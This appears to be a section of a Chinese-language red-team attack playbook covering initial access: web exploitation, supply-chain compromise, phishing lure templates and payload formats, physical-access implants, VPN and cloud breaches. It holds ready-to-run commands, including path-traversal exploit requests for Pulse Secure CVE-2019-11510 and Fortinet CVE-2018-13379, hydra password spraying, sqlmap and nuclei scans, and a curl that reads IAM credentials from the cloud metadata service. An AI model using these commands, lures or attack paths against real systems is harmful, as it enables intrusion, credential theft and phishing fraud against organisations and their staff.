# 二、边界突破阶段（Initial Access）

## 二、边界突破阶段（Initial Access）

### 2.1 Web 漏洞利用（高频突破点）

| 漏洞类型 | 检测工具 | 利用方式 |
|---------|---------|---------|
| SQL 注入 | sqlmap | 数据提取 → 写 shell → OS 命令 |
| SSTI | sstimap | 模板注入 → RCE |
| 文件上传 | 手工 + Burp | Webshell → 反弹 shell |
| 反序列化 | ysoserial/marshalsec | Java/PHP/Python RCE |
| SSRF | 手工 | 内网探测 → 云元数据 → AK/SK |
| 未授权访问 | nuclei | Spring Actuator / Nacos / Redis |
| XSS → Cookie | xsstrike | 管理员会话劫持 |

```bash
# SQL 注入自动化
sqlmap -u "https://target.com/api?id=1" --batch --dbs --random-agent

# SSTI 检测
sstimap -u "https://target.com/search?q=test"

# Nuclei 批量扫描
nuclei -l alive.txt -severity critical,high -tags cve,sqli,rce -o vulns.txt
```

### 2.2 供应链攻击

**攻击路径**：
1. 识别目标使用的第三方组件/服务商
2. 攻击供应商获取代码签名/更新推送权限
3. 通过合法更新通道投递恶意载荷

**常见入口**：
- 开源组件投毒（npm/pip/maven）
- SaaS 服务商 API 滥用
- 外包人员权限利用
- 共享 IT 服务商横向渗透

### 2.3 钓鱼攻击

**邮件钓鱼**：
```
主题模板：
- [紧急] VPN 证书即将过期，请立即更新
- [IT通知] 邮箱存储空间不足，请清理
- [HR] 2024年度绩效考核结果查询
- [财务] 报销系统升级，请重新登录确认
```

**载荷类型**：
- Office 宏文档（.docm/.xlsm）
- LNK 快捷方式（伪装 PDF）
- HTML 走私（HTML Smuggling）
- ISO/IMG 镜像（绕过 MOTW）
- OneNote 嵌入脚本

**OAuth 钓鱼**（2025 新趋势）：
- 构造恶意 OAuth 应用请求权限
- 用户授权后获取邮箱/文件访问权限
- 无需密码，绕过 MFA

### 2.4 近源渗透（Physical Access）

| 手法 | 工具 | 效果 |
|------|------|------|
| BadUSB | Rubber Ducky / WiFi Ducky | 键盘注入 → 反弹 shell |
| 恶意充电宝 | O.MG Cable | 伪装数据线植入后门 |
| WiFi 钓鱼 | Fluxion / WiFi Pineapple | 伪造热点 → 凭据捕获 |
| RFID 克隆 | Proxmark3 | 门禁卡复制 → 物理进入 |
| 网络植入 | Raspberry Pi / LAN Turtle | 内网持久接入点 |

```bash
# Fluxion WiFi 钓鱼
fluxion  # 交互式选择目标 AP → 创建伪造热点 → 捕获 WPA 密码

# BadUSB 联动 Cobalt Strike
# 通过 USB 注入 PowerShell 下载器 → 上线 C2
```

### 2.5 VPN/远程接入突破

```bash
# Pulse Secure VPN（CVE-2019-11510）
curl -k "https://vpn.target.com/dana-na/../dana/html5acc/guacamole/../../../etc/passwd?/dana/html5acc/guacamole/"

# Fortinet VPN（CVE-2018-13379）
curl -k "https://vpn.target.com/remote/fgt_lang?lang=/../../../..//////////dev/cmdb/sslvpn_websession"

# 通用：密码喷洒
hydra -L users.txt -P passwords.txt vpn.target.com https-form-post
```

### 2.6 云服务突破

```bash
# AWS S3 桶枚举
aws s3 ls s3://target-bucket --no-sign-request

# 云元数据 SSRF
curl http://169.254.169.254/latest/meta-data/iam/security-credentials/

# Azure AD 密码喷洒
# 使用 MSOLSpray / Spray 工具
```

---

